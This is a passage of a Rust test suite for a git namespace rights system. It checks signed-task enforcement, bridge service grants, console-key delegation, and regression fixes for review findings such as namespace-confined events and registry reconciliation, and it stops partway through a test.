    ok(&send_v(&f.vtc.state, &f.admin, &old, admin_view.clone()).await);
    let did = pq_member(&f).await;
    ok(&grant(&f, &f.admin, &did, "git.commit.sign", "github.com/acme").await);
    let out = send_v(&f.vtc.state, &f.admin, &old, admin_view.clone()).await;
    assert_eq!(code(&out), "unsupportedVersion");
    assert!(message(&out).contains("view/0.7"), "{}", message(&out));
    let current = ok(&send(&f.vtc.state, &f.admin, "view", admin_view).await);
    assert!(current.to_string().contains(&did));
}

#[tokio::test]
async fn a_proof_required_git_ns_task_is_refused_unsigned() {
    let f = fixture().await;
    let doc: TrustTask<Value> = vta_sdk::trust_task_sign::build_unsigned(
        &uri("right/grant"),
        json!({ "subject": f.bob.did, "right": "git.commit.sign", "resource": "github.com/acme" }),
        &f.admin.did,
        TEST_VTC_DID,
    )
    .unwrap();
    let out = dispatch_trust_task_core(
        &f.vtc.state,
        &JoinAuthCtx::rest(),
        &serde_json::to_vec(&doc).unwrap(),
    )
    .await;
    assert_eq!(code(&out), "proofRequired");
}

/// `git-ns/view` once declared its proof RECOMMENDED and answered an
/// unsigned read from the transport's authenticated sender; every version
/// since 0.4 requires it, and the spine refuses it before `handle_view`
/// ever sees it.
#[tokio::test]
async fn view_is_refused_unsigned() {
    let f = fixture().await;
    let doc: TrustTask<Value> =
        vta_sdk::trust_task_sign::build_unsigned(&uri("view"), json!({}), &f.bob.did, TEST_VTC_DID)
            .unwrap();
    let out = dispatch_trust_task_core(
        &f.vtc.state,
        &JoinAuthCtx::rest(),
        &serde_json::to_vec(&doc).unwrap(),
    )
    .await;
    assert_eq!(code(&out), "proofRequired");
}

// ── the bridge's service grant ──────────────────────────────────────────────

#[tokio::test]
async fn a_bound_bridge_namespace_grants_its_bridge_commit_sign_and_nothing_else() {
    let f = fixture().await;
    let body = ok(&send(
        &f.vtc.state,
        &f.admin,
        "namespace/bind",
        json!({ "forge": "github.com", "owner": "acme", "mode": "bridge" }),
    )
    .await);
    let ns = body["namespace"]["id"].as_str().unwrap().to_string();
    let job = f.bridge.jobs.lock().unwrap()[0].1["jobId"].clone();
    ok(&send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/event",
        json!({ "namespace": ns, "event": { "type": "bindCompleted", "jobId": job, "ownerId": "1", "kind": "organization" } }),
    )
    .await);

    // Recorded as a service grant: the community itself is the granter, and
    // the bridge — not a member — holds `git.commit.sign` on the namespace.
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let rows = snap.rows(&Scope::Namespace(ns.clone()));
    let grant_row = rows
        .iter()
        .find(|r| r.subject == f.bridge_party.did)
        .expect("the bridge holds a service grant");
    assert_eq!(grant_row.right, super::model::Right::CommitSign);
    assert_eq!(grant_row.granted_by, TEST_VTC_DID);
    assert!(!grant_row.subject_was_member);

    // Published like any other commit right.
    let registry = MockRegistryClient::new();
    projection::reconcile(
        &f.vtc.state,
        &registry,
        TEST_VTC_DID,
        &mut Backoff::default(),
    )
    .await
    .unwrap();
    let key = projection::tuple_key(&f.bridge_party.did, "git.commit.sign", "github.com/acme");
    let record = registry
        .trust_records()
        .await
        .get(&key)
        .cloned()
        .expect("published");
    // Who granted it stays inside the VTC, even when it is the VTC.
    assert!(record["context"].get("grantedBy").is_none());

    // The default policy's exception is exact: a grant to any other
    // non-member — even one naming the bridge's right — is still refused.
    let out = grant(
        &f,
        &f.admin,
        &f.stranger.did,
        "git.commit.sign",
        "github.com/acme",
    )
    .await;
    assert_eq!(code(&out), "git-ns:policyDenied");

    // A departure sweep does not touch it: the bridge never was a member.
    super::lifecycle::sweep(&f.vtc.state).await.unwrap();
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    assert!(
        snap.rows(&Scope::Namespace(ns.clone()))
            .iter()
            .any(|r| r.subject == f.bridge_party.did)
    );

    // Unbinding ends it with everything else.
    let out = ok(&send(
        &f.vtc.state,
        &f.admin,
        "namespace/unbind",
        json!({ "namespace": ns }),
    )
    .await);
    assert_eq!(
        out["rightsRevoked"], 2,
        "the admin's ns.admin and the bridge's grant"
    );
}

// ── console-key delegation (#1684, #1692) ───────────────────────────────────

#[tokio::test]
async fn a_console_key_acts_as_its_admin_and_a_revoked_one_as_nobody() {
    let f = fixture().await;
    let console = Party::new();
    crate::acl::console_key::enrol_delegation(
        &f.vtc.state.console_keys_ks,
        &f.vtc.state.acl_ks,
        &console.did,
        &f.admin.did,
        Some("browser".into()),
        None,
    )
    .await
    .unwrap();
    // The console key binds as the admin: the binder, and the first
    // `git.ns.admin`, is the admin DID, not the key.
    let body = ok(&send(
        &f.vtc.state,
        &console,
        "namespace/bind",
        json!({ "forge": "github.com", "owner": "acme", "mode": "manual" }),
    )
    .await);
    let ns = body["namespace"]["id"].as_str().unwrap().to_string();
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    assert_eq!(
        super::rules::admins(&snap, &ns, super::ops::now()),
        vec![f.admin.did.clone()]
    );
    // …and grants with the admin's git rights.
    ok(&grant(
        &f,
        &console,
        &f.bob.did,
        "git.repo.create",
        "github.com/acme",
    )
    .await);

    crate::acl::console_key::revoke_delegation(
        &f.vtc.state.console_keys_ks,
        &console.did,
        &f.admin.did,
    )
    .await
    .unwrap();
    let out = grant(
        &f,
        &console,
        &f.carol.did,
        "git.repo.create",
        "github.com/acme",
    )
    .await;
    assert_eq!(code(&out), "permissionDenied");
}

// ── the bridge's ext report ─────────────────────────────────────────────────

#[tokio::test]
async fn the_bridges_ext_report_reaches_the_admin_rows() {
    let f = fixture().await;
    let body = ok(&send(
        &f.vtc.state,
        &f.admin,
        "namespace/bind",
        json!({ "forge": "github.com", "owner": "acme", "mode": "bridge" }),
    )
    .await);
    let ns = body["namespace"]["id"].as_str().unwrap().to_string();
    let job = f.bridge.jobs.lock().unwrap()[0].1["jobId"].clone();
    ok(&send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/event",
        json!({
            "namespace": ns,
            "event": { "type": "bindCompleted", "jobId": job, "ownerId": "1", "kind": "organization" },
            "ext": { "org.openvtc.git-ns": { "namespace": {
                "installationId": "55120033", "appSlug": "acme-vgi",
                "missingPermissions": ["organization_administration"],
                "orgRulesets": true
            } } },
        }),
    )
    .await);
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let status = snap.namespace(&ns).unwrap().forge_status.clone().unwrap();
    assert_eq!(status.installation_id.as_deref(), Some("55120033"));
    assert_eq!(
        status.missing_permissions,
        vec!["organization_administration"]
    );
    assert_eq!(status.org_rulesets, Some(true));

    // A repository's guard and step outcomes, from an inspect result.
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "repo/adopt",
        json!({ "resource": "github.com/acme/widgets", "owners": [f.bob.did] }),
    )
    .await);
    let inspect = super::bridge::list_jobs(&f.vtc.state.git_ns.jobs_ks)
        .await
        .unwrap()
        .into_iter()
        .find(|j| j.kind == super::bridge::JobKind::Inspect)
        .unwrap();
    ok(&send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/result",
        json!({
            "jobId": inspect.job_id, "outcome": "partial",
            "repo": { "resource": "github.com/acme/widgets", "forgeId": "7" },
            "steps": [{ "step": "requiredCheck", "outcome": "failed", "detail": "not required" }],
            "ext": { "org.openvtc.git-ns": { "repo": { "guard": "codeOwnerReview" } } },
        }),
    )
    .await);
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let repo = snap.repo_at("github.com/acme/widgets").unwrap();
    assert_eq!(repo.forge_report.guard.as_deref(), Some("codeOwnerReview"));
    assert_eq!(repo.forge_report.steps.len(), 1);
}

// ── the admin and activity reads ────────────────────────────────────────────

#[tokio::test]
async fn a_namespace_admin_reads_their_activity_and_nobody_elses() {
    let f = fixture().await;
    let ns = bind_manual(&f).await;
    ok(&grant(&f, &f.admin, &f.bob.did, "git.ns.admin", "github.com/acme").await);

    // Bob administers the namespace; he is not a community administrator.
    let body = ok(&send(&f.vtc.state, &f.bob, "activity/list", json!({})).await);
    let items = body["items"].as_array().unwrap();
    assert!(items.iter().any(|i| i["action"] == "gitNs.right.granted"
        && i["subject"] == json!(f.bob.did)
        && i["namespace"] == json!(ns)));

    // Carol administers nothing.
    let out = send(&f.vtc.state, &f.carol, "activity/list", json!({})).await;
    assert_eq!(code(&out), "git-ns/activity/list:notAdministrator");

    // The community administrator reads the linked accounts.
    let body = ok(&send(&f.vtc.state, &f.admin, "account/list", json!({})).await);
    assert!(body["accounts"].as_array().unwrap().is_empty());
}

// ── review of #1694: regression tests, one or more per finding ──────────────

/// Bind `github.com/acme` through the bridge; returns its id.
async fn bind_bridge(f: &Fixture) -> String {
    let body = ok(&send(
        &f.vtc.state,
        &f.admin,
        "namespace/bind",
        json!({ "forge": "github.com", "owner": "acme", "mode": "bridge" }),
    )
    .await);
    let ns = body["namespace"]["id"].as_str().unwrap().to_string();
    let job = f
        .bridge
        .jobs
        .lock()
        .unwrap()
        .iter()
        .rev()
        .find(|(_, p)| p["kind"] == "beginBind")
        .unwrap()
        .1["jobId"]
        .clone();
    ok(&send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/event",
        json!({ "namespace": ns, "event": { "type": "bindCompleted", "jobId": job, "ownerId": "1", "kind": "organization" } }),
    )
    .await);
    ns
}

/// Adopt `resource` for Bob in a bridge namespace, and give it `forge_id`
/// through the inspection result, as a bridge does.
async fn adopt_with_forge_id(f: &Fixture, resource: &str, forge_id: &str) {
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "repo/adopt",
        json!({ "resource": resource, "owners": [f.bob.did] }),
    )
    .await);
    let inspect = super::bridge::list_jobs(&f.vtc.state.git_ns.jobs_ks)
        .await
        .unwrap()
        .into_iter()
        .find(|j| j.kind == super::bridge::JobKind::Inspect && j.payload["repo"] == resource)
        .unwrap();
    ok(&send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/result",
        json!({
            "jobId": inspect.job_id, "outcome": "succeeded",
            "repo": { "resource": resource, "forgeId": forge_id },
            "steps": [{ "step": "requiredCheck", "outcome": "unchanged" }],
        }),
    )
    .await);
}

async fn event(f: &Fixture, ns: &str, event: Value) -> TrustTaskOutcome {
    send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/event",
        json!({ "namespace": ns, "event": event }),
    )
    .await
}

async fn reconcile(f: &Fixture, registry: &MockRegistryClient) -> projection::PassReport {
    projection::reconcile(
        &f.vtc.state,
        registry,
        TEST_VTC_DID,
        &mut Backoff::default(),
    )
    .await
    .unwrap()
}

async fn desired_now(f: &Fixture) -> std::collections::BTreeMap<String, projection::Tuple> {
    let view = projection::ProjectionView::load(&f.vtc.state)
        .await
        .unwrap();
    projection::desired_all(&f.vtc.state, &view, super::ops::now())
        .await
        .unwrap()
}

// Finding 1 — bridge event scope.

/// The reviewer's reproduction: A is renamed away (webhook lost), B is created
/// at A's old name (webhook lost), then B is renamed. B's rename names A's old
/// resource as `from`; matched by name it would carry A's grants onto B.
#[tokio::test]
async fn finding_1_a_rename_of_a_repository_reusing_a_lost_name_does_not_move_its_grants() {
    let f = fixture().await;
    let ns = bind_bridge(&f).await;
    adopt_with_forge_id(&f, "github.com/acme/widgets", "100").await;
    ok(&grant(
        &f,
        &f.bob,
        &f.carol.did,
        "git.commit.sign",
        "github.com/acme/widgets",
    )
    .await);
    // Lost: A renamed widgets → widgets-old; lost: B created at widgets as 200.
    ok(&event(
        &f,
        &ns,
        json!({ "type": "repoRenamed", "forgeId": "200", "from": "github.com/acme/widgets", "to": "github.com/acme/gadgets" }),
    )
    .await);
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let a = snap.repo_at("github.com/acme/widgets").unwrap();
    assert_eq!(a.forge_id.as_deref(), Some("100"), "A was not taken for B");
    assert!(snap.repo_at("github.com/acme/gadgets").is_none());
    let want = desired_now(&f).await;
    assert!(
        want.values()
            .all(|t| t.resource != "github.com/acme/gadgets"),
        "no right of A's is published on B's new name"
    );
}

/// The same sequence when B's `repoCreatedUnmanaged` does arrive: the name's
/// new holder displaces A, whose rights are withdrawn, and B's later rename
/// carries nothing.
#[tokio::test]
async fn finding_1_a_repository_created_at_a_governed_name_detaches_the_old_one() {
    let f = fixture().await;
    let ns = bind_bridge(&f).await;
    adopt_with_forge_id(&f, "github.com/acme/widgets", "100").await;
    ok(&event(
        &f,
        &ns,
        json!({ "type": "repoCreatedUnmanaged", "forgeId": "200", "resource": "github.com/acme/widgets" }),
    )
    .await);
    ok(&event(
        &f,
        &ns,
        json!({ "type": "repoRenamed", "forgeId": "200", "from": "github.com/acme/widgets", "to": "github.com/acme/gadgets" }),
    )
    .await);
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    assert!(
        snap.repos
            .iter()
            .all(|r| r.forge_id.as_deref() != Some("100")),
        "the displaced repository is detached and folded away"
    );
    let b = snap.repo_at("github.com/acme/gadgets").unwrap();
    assert_eq!(b.state, RepoState::Unmanaged);
    assert!(snap.rows(&Scope::Repo(b.id.clone())).is_empty());
    let want = desired_now(&f).await;
    assert!(want.values().all(|t| !t.resource.starts_with("github.com/acme/")
        || t.resource == "github.com/acme"));
}

/// Every resource an event names must be a repository of the event's own
/// namespace; a repository leaving it is detached, never moved.
#[tokio::test]
async fn finding_1_events_are_confined_to_their_namespace_and_a_transfer_out_detaches() {
    let f = fixture().await;
    let ns = bind_bridge(&f).await;
    adopt_with_forge_id(&f, "github.com/acme/widgets", "100").await;
    let widgets_id = Snapshot::load(&f.vtc.state.git_ns)
        .await
        .unwrap()
        .repo_at("github.com/acme/widgets")
        .unwrap()
        .id
        .clone();
    // A second namespace of this VTC, governed separately.
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "namespace/bind",
        json!({ "forge": "github.com", "owner": "beta", "mode": "manual" }),
    )
    .await);
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "repo/adopt",
        json!({ "resource": "github.com/beta/tools", "owners": [f.carol.did] }),
    )
    .await);

    for bad in [
        json!({ "type": "repoDeleted", "forgeId": "9", "resource": "github.com/beta/tools" }),
        json!({ "type": "repoCreatedUnmanaged", "forgeId": "9", "resource": "codeberg.org/acme/x" }),
        json!({ "type": "repoRenamed", "forgeId": "100", "from": "github.com/acme/widgets", "to": "github.com/beta/widgets" }),
        json!({ "type": "repoTransferred", "forgeId": "9", "from": "github.com/beta/tools", "to": "github.com/acme/tools" }),
    ] {
        let out = event(&f, &ns, bad.clone()).await;
        assert_eq!(code(&out), "permissionDenied", "{bad}");
    }
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    assert_eq!(
        snap.repo_at("github.com/beta/tools").unwrap().state,
        RepoState::Active
    );
    assert_eq!(
        snap.repo_at("github.com/acme/widgets").unwrap().state,
        RepoState::Active
    );

    // Transferred into another bound namespace: detached, rights withdrawn,
    // nothing carried into `beta`.
    ok(&event(
        &f,
        &ns,
        json!({ "type": "repoTransferred", "forgeId": "100", "from": "github.com/acme/widgets", "to": "github.com/beta/widgets" }),
    )
    .await);
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let a = snap.repo(&widgets_id).unwrap();
    assert_eq!(a.state, RepoState::Detached);
    assert_eq!(a.resource, "github.com/acme/widgets");
    assert_eq!(
        a.forge_id, None,
        "a detached row is not addressable by forge id"
    );
    assert!(snap.rows(&Scope::Repo(a.id.clone())).is_empty());
    assert!(snap.repo_at("github.com/beta/widgets").is_none());
}

// Finding 2 — nothing of who granted or why is published.

#[tokio::test]
async fn finding_2_no_published_record_names_its_granter_or_a_reason() {
    let f = fixture().await;
    bind_bridge(&f).await;
    adopt_with_forge_id(&f, "github.com/acme/widgets", "100").await;
    ok(&send(
        &f.vtc.state,
        &f.bob,
        "right/grant",
        json!({ "subject": f.carol.did, "right": "git.repo.maintain", "resource": "github.com/acme/widgets", "reason": "secret" }),
    )
    .await);
    let registry = MockRegistryClient::new();
    reconcile(&f, &registry).await;
    let records = registry.trust_records().await;
    assert!(records.len() >= 6, "admin, bridge, bob, carol");
    for record in records.values() {
        let context = record["context"].as_object().unwrap();
        assert!(!context.contains_key("grantedBy"), "{record}");
        assert!(!context.contains_key("reason"), "{record}");
        assert!(!record.to_string().contains("secret"));
        for key in context.keys() {
            assert!(
                ["framework", "activeFrom", "activeTo", "impliedBy", "origin"]
                    .contains(&key.as_str()),
                "unexpected context member {key}"
            );
        }
    }
}

// Finding 3 — one writer per registry key.

async fn map_members_to(f: &Fixture, resource: &str) {
    f.vtc.state.config.write().await.hooks.git_trust = Some(crate::hooks::GitTrustHooksConfig {
        grant_on_role: std::collections::BTreeMap::from([(
            "member".to_string(),
            resource.to_string(),
        )]),
        revoke_with_membership: true,
    });
}

/// A v0.1 role-derived grant inside a bound namespace is a second source of
/// the projection's own; revoking an explicit grant of the same key does not
/// withdraw what the role still wants.
#[tokio::test]
async fn finding_3_a_role_derived_grant_is_a_source_and_survives_a_revoke_of_the_same_key() {
    let f = fixture().await;
    let res = active_repo(&f).await;
    map_members_to(&f, &res).await;
    let registry = MockRegistryClient::new();
    reconcile(&f, &registry).await;
    let key = projection::tuple_key(&f.carol.did, "git.commit.sign", &res);
    let record = registry.trust_records().await.get(&key).cloned().unwrap();
    assert_eq!(record["context"]["origin"], "roleDerived");

    // An explicit grant of the same key, then its revoke.
    ok(&grant(&f, &f.bob, &f.carol.did, "git.commit.sign", &res).await);
    reconcile(&f, &registry).await;
    ok(&send(
        &f.vtc.state,
        &f.bob,
        "right/revoke",
        json!({ "subject": f.carol.did, "right": "git.commit.sign", "resource": res }),
    )
    .await);
    reconcile(&f, &registry).await;
    let record = registry
        .trust_records()
        .await
        .get(&key)
        .cloned()
        .expect("the role still wants it: not withdrawn");
    assert_eq!(record["context"]["origin"], "roleDerived");

    // The member leaves: now no source wants it.
    crate::acl::delete_acl_entry(&f.vtc.state.acl_ks, &f.carol.did)
        .await
        .unwrap();
    reconcile(&f, &registry).await;
    assert!(!registry.trust_records().await.contains_key(&key));
}

/// The verify pass: a record the registry lost is put again, one it holds that
/// nothing wants is deleted — also after the mirror was lost (a restore).
#[tokio::test]
async fn finding_3_verify_repairs_the_registry_and_rebuilds_a_lost_mirror() {
    let f = fixture().await;
    let res = active_repo(&f).await;
    let registry = MockRegistryClient::new();
    reconcile(&f, &registry).await;
    let wanted = projection::tuple_key(&f.bob.did, "git.commit.sign", &res);
    let stray = |did: &str| {
        json!({
            "entity_id": did, "authority_id": TEST_VTC_DID,
            "action": "git.commit.sign", "resource": res,
            "record_type": "authorization", "authorized": true, "context": {},
        })
    };

    registry.forget_trust_record(&wanted).await;
    registry.plant_trust_record(stray(&f.stranger.did)).await;
    let report = projection::verify(
        &f.vtc.state,
        &registry,
        TEST_VTC_DID,
        &mut Backoff::default(),
    )
    .await
    .unwrap()
    .expect("the mock registry enumerates");
    assert_eq!((report.put, report.deleted), (1, 1));
    let records = registry.trust_records().await;
    assert!(records.contains_key(&wanted));
    assert!(!records.contains_key(&projection::tuple_key(
        &f.stranger.did,
        "git.commit.sign",
        &res
    )));

    // A restore: the mirror is gone, and the registry holds a stray. A plain
    // reconcile cannot see it; verify rebuilds the mirror first and does.
    for key in projection::published(&f.vtc.state).await.unwrap().keys() {
        f.vtc
            .state
            .git_ns
            .projection_ks
            .remove(format!("t:{key}"))
            .await
            .unwrap();
    }
    registry.plant_trust_record(stray(&f.carol.did)).await;
    let report = projection::verify(
        &f.vtc.state,
        &registry,
        TEST_VTC_DID,
        &mut Backoff::default(),
    )
    .await
    .unwrap()
    .unwrap();
    assert_eq!((report.put, report.deleted), (0, 1));
    assert!(
        !registry
            .trust_records()
            .await
            .contains_key(&projection::tuple_key(
                &f.carol.did,
                "git.commit.sign",
                &res
            ))
    );
    assert_eq!(
        projection::published(&f.vtc.state).await.unwrap().len(),
        registry.trust_records().await.len()
    );
}

// Finding 4 — the console reads are for community administrators.

/// The four community-wide reads' own task slugs (short form, `uri()`
/// resolves each to its `/0.1`).
const COMMUNITY_ADMIN_READS: [&str; 4] = [
    "right/list",
    "account/list",
    "right/issued-by-departed",
    "projection/show",
];

#[tokio::test]
async fn finding_4_the_console_reads_refuse_a_context_scoped_admin() {
    let f = fixture().await;
    bind_manual(&f).await;

    // An admin whose ACL row is scoped to one context: holds the `admin`
    // role, but not the community-administrator capability these reads need.
    let scoped = Party::new();
    store_acl_entry(
        &f.vtc.state.acl_ks,
        &VtcAclEntry {
            did: scoped.did.clone(),
            admin: crate::acl::legacy_seed_authority(&VtcRole::Admin, &["ops"]),
            delegated_by: None,
            role: VtcRole::Admin,
            label: None,
            created_at: 0,
            created_by: "test".into(),
            updated_at: None,
            updated_by: None,
            expires_at: None,
            resource_grants: Vec::new(),
            group_grants: Vec::new(),
            label_set_by_subject: false,
            lineage: Default::default(),
            suspension: None,
        },
    )
    .await
    .unwrap();
    crate::members::store_member(
        &f.vtc.state.members_ks,
        &crate::members::Member::fresh(&scoped.did),
    )
    .await
    .unwrap();

    for task in COMMUNITY_ADMIN_READS {
        let out = send(&f.vtc.state, &scoped, task, json!({})).await;
        assert!(
            code(&out).ends_with(":notCommunityAdministrator"),
            "{task}: {}",
            code(&out)
        );
    }
    // `f.admin`'s own ACL row (`seed_acl`) carries no `allowed_contexts`: the
    // community-administrator capability, which each of these answers.
    for task in COMMUNITY_ADMIN_READS {
        ok(&send(&f.vtc.state, &f.admin, task, json!({})).await);
    }
}

// Finding 5 — finishing one's own reservation needs no administrator.

#[tokio::test]
async fn finding_5_under_the_default_config_an_owner_adopts_their_own_reservation() {
    let f = fixture().await;
    assert!(GitNsConfig::default().elevated_requires_admin);
    let ns = bind_manual(&f).await;
    ok(&grant(
        &f,
        &f.admin,
        &f.bob.did,
        "git.repo.create",
        "github.com/acme",
    )
    .await);
    ok(&send(
        &f.vtc.state,
        &f.bob,
        "repo/create",
        json!({ "namespace": ns, "name": "gadgets", "visibility": "public" }),
    )
    .await);
    let body = ok(&send(
        &f.vtc.state,
        &f.bob,
        "repo/adopt",
        json!({ "resource": "github.com/acme/gadgets", "owners": [f.bob.did] }),
    )
    .await);
    assert_eq!(body["repo"]["state"], "active");

    // Everything else elevated still needs an administrator by default.
    let out = send(
        &f.vtc.state,
        &f.bob,
        "repo/transfer",
        json!({ "resource": "github.com/acme/gadgets", "to": f.carol.did }),
    )
    .await;
    assert_eq!(code(&out), "permissionDenied");
}

// Finding 6 — an account link is for the right forge, and in time.

async fn link(f: &Fixture, who: &Party) -> String {
    ok(&send(
        &f.vtc.state,
        who,
        "account/link",
        json!({ "forge": "github.com" }),
    )
    .await)["linkId"]
        .as_str()
        .unwrap()
        .to_string()
}

async fn link_state(f: &Fixture, who: &Party, id: String) -> Value {
    ok(&send(
        &f.vtc.state,
        who,
        "account/link-status",
        json!({ "linkId": id }),
    )
    .await)["state"]
        .clone()
}

#[tokio::test]
async fn finding_6_account_linked_is_refused_on_another_forge_or_after_expiry() {
    let f = fixture().await;
    let ns = bind_bridge(&f).await;
    let last_job = |f: &Fixture| f.bridge.jobs.lock().unwrap().last().unwrap().1["jobId"].clone();
    // Another forge's identity.
    let id = link(&f, &f.bob).await;
    let out = event(
        &f,
        &ns,
        json!({ "type": "accountLinked", "jobId": last_job(&f), "account": { "forge": "codeberg.org", "id": "1", "login": "bob" } }),
    )
    .await;
    assert_eq!(code(&out), "permissionDenied");
    assert_eq!(link_state(&f, &f.bob, id).await, "failed");

    // After the attempt lapsed.
    let id = link(&f, &f.carol).await;
    let mut attempt = store::get_link(&f.vtc.state.git_ns.ks, &id)
        .await
        .unwrap()
        .unwrap();
    attempt.expires_at = vti_rooms::clock::parse_rfc3339("2020-01-01T00:00:00Z").unwrap();
    store::put_link(&f.vtc.state.git_ns.ks, &attempt)
        .await
        .unwrap();
    let out = event(
        &f,
        &ns,
        json!({ "type": "accountLinked", "jobId": last_job(&f), "account": { "forge": "github.com", "id": "2", "login": "carol" } }),
    )
    .await;
    assert_eq!(code(&out), "permissionDenied");
    assert_eq!(link_state(&f, &f.carol, id).await, "expired");
    let accounts = super::bridge::linked_accounts(&f.vtc.state).await.unwrap();
    assert!(accounts.is_empty());

    // A good link goes through the members write path: the member's other
    // extensions survive it.
    crate::members::storage::edit_member(&f.vtc.state.members_ks, &f.bob.did, |m| {
        m.extensions = json!({ "note": "kept" });
        true
    })
    .await
    .unwrap();
    let id = link(&f, &f.bob).await;
    ok(&event(
        &f,
        &ns,
        json!({ "type": "accountLinked", "jobId": last_job(&f), "account": { "forge": "github.com", "id": "3", "login": "bob" } }),
    )
    .await);
    assert_eq!(link_state(&f, &f.bob, id).await, "linked");
    let bob = crate::members::get_member(&f.vtc.state.members_ks, &f.bob.did)
        .await
        .unwrap()
        .unwrap();
    assert_eq!(bob.extensions["note"], "kept");
    assert_eq!(bob.extensions["forges"]["github.com"]["login"], "bob");
}

// Finding 7 — an expiring right never keeps the last-admin or last-owner rule.

#[tokio::test]
async fn finding_7_an_expiring_co_admin_or_co_owner_does_not_count_toward_the_last() {
    let f = fixture().await;
    let res = active_repo(&f).await;
    let later = "2099-01-01T00:00:00Z";
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "right/grant",
        json!({ "subject": f.carol.did, "right": "git.ns.admin", "resource": "github.com/acme", "expiresAt": later }),
    )
    .await);
    let out = send(
        &f.vtc.state,
        &f.admin,
        "right/revoke",
        json!({ "subject": f.admin.did, "right": "git.ns.admin", "resource": "github.com/acme" }),
    )
    .await;
    assert_eq!(code(&out), "git-ns:lastAdmin");

    ok(&send(
        &f.vtc.state,
        &f.admin,
        "right/grant",
        json!({ "subject": f.carol.did, "right": "git.repo.own", "resource": res, "expiresAt": later }),
    )
    .await);
    let out = send(
        &f.vtc.state,
        &f.admin,
        "right/revoke",
        json!({ "subject": f.bob.did, "right": "git.repo.own", "resource": res }),
    )
    .await;
    assert_eq!(code(&out), "git-ns:lastOwner");
}

// Finding 8 — the departure sweep keeps the departed member's DID out of the log.

#[tokio::test]
async fn finding_8_departure_audit_rows_carry_no_plaintext_departed_did() {
    let f = fixture().await;
    let res = active_repo(&f).await;
    ok(&grant(&f, &f.bob, &f.carol.did, "git.commit.sign", &res).await);
    let before: std::collections::BTreeSet<Vec<u8>> = f
        .vtc
        .state
        .audit_ks
        .prefix_iter_raw(Vec::new())
        .await
        .unwrap()
        .into_iter()
        .map(|(k, _)| k)
        .collect();
    crate::acl::delete_acl_entry(&f.vtc.state.acl_ks, &f.bob.did)
        .await
        .unwrap();
    assert!(super::lifecycle::sweep(&f.vtc.state).await.unwrap());
    let new: Vec<Value> = f
        .vtc
        .state
        .audit_ks
        .prefix_iter_raw(Vec::new())
        .await
        .unwrap()
        .into_iter()
        .filter(|(k, _)| !before.contains(k))
        .map(|(_, v)| serde_json::from_slice(&v).unwrap())
        .collect();
    // The review of the grant Bob made (phase C3, VTI-ACL-071) is an action
    // item for the administrators, and names whose grants they are reviewing,
    // as every `acl.grants.review` does; the sweep's own rows do not.
    let (review, new): (Vec<Value>, Vec<Value>) = new
        .into_iter()
        .partition(|r| r["event"]["type"] == "TaskConsentRecorded");
    assert!(
        review
            .iter()
            .any(|r| r["event"]["data"]["task"] == "urn:openvtc:vtc:acl:grants-review"),
        "the grant Bob issued goes to review"
    );
    assert!(new.len() >= 2, "the revocation and the orphaning");
    for row in &new {
        assert!(
            !row.to_string().contains(&f.bob.did),
            "the departed member's DID in plaintext: {row}"
        );
        assert_eq!(row["actor_did_plain"], TEST_VTC_DID, "{row}");
    }
}

// Finding 9.

/// 9a — a name whose previous records are still being withdrawn cannot be
/// created or adopted again until they are gone.
#[tokio::test]
async fn finding_9a_create_and_adopt_wait_for_an_old_names_withdrawal() {
    let f = fixture().await;
    let ns = bind_bridge(&f).await;
    adopt_with_forge_id(&f, "github.com/acme/widgets", "100").await;
    let registry = MockRegistryClient::new();
    reconcile(&f, &registry).await;
    // Renamed on the forge: the old name is free there, but its records are
    // still in the registry until the projector withdraws them.
    ok(&event(
        &f,
        &ns,
        json!({ "type": "repoRenamed", "forgeId": "100", "from": "github.com/acme/widgets", "to": "github.com/acme/widgets-core" }),
    )
    .await);
    let create = json!({ "namespace": ns, "name": "widgets", "visibility": "public", "owners": [f.bob.did] });
    let out = send(&f.vtc.state, &f.admin, "repo/create", create.clone()).await;
    assert_eq!(code(&out), "unavailable");
    let out = send(
        &f.vtc.state,
        &f.admin,
        "repo/adopt",
        json!({ "resource": "github.com/acme/widgets", "owners": [f.carol.did] }),
    )
    .await;
    assert_eq!(code(&out), "unavailable");

    reconcile(&f, &registry).await;
    ok(&send(&f.vtc.state, &f.admin, "repo/create", create).await);
}

/// 9b — a later report naming the installation clears `installationRemoved`.
#[tokio::test]
async fn finding_9b_a_later_installation_report_clears_installation_removed() {
    let f = fixture().await;
    let ns = bind_bridge(&f).await;
    ok(&event(&f, &ns, json!({ "type": "installationRemoved" })).await);
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    assert!(snap.namespace(&ns).unwrap().installation_removed);
    ok(&send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/event",
        json!({
            "namespace": ns,
            "event": { "type": "repoDeleted", "forgeId": "999", "resource": "github.com/acme/nothing" },
            "ext": { "org.openvtc.git-ns": { "namespace": { "installationId": "55120034" } } },
        }),
    )
    .await);
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    assert!(!snap.namespace(&ns).unwrap().installation_removed);
}

/// 9c — a result that lands while its job's send is in flight is not
/// overwritten by the dispatcher's write-back.
#[tokio::test]
async fn finding_9c_a_result_racing_the_send_survives_the_write_back() {
    let f = fixture().await;
    let ns = bind_bridge(&f).await;
    ok(&send(
        &f.vtc.state,
        &f.admin,
        "repo/create",
        json!({ "namespace": ns, "name": "gadgets", "visibility": "public", "owners": [f.bob.did] }),
    )
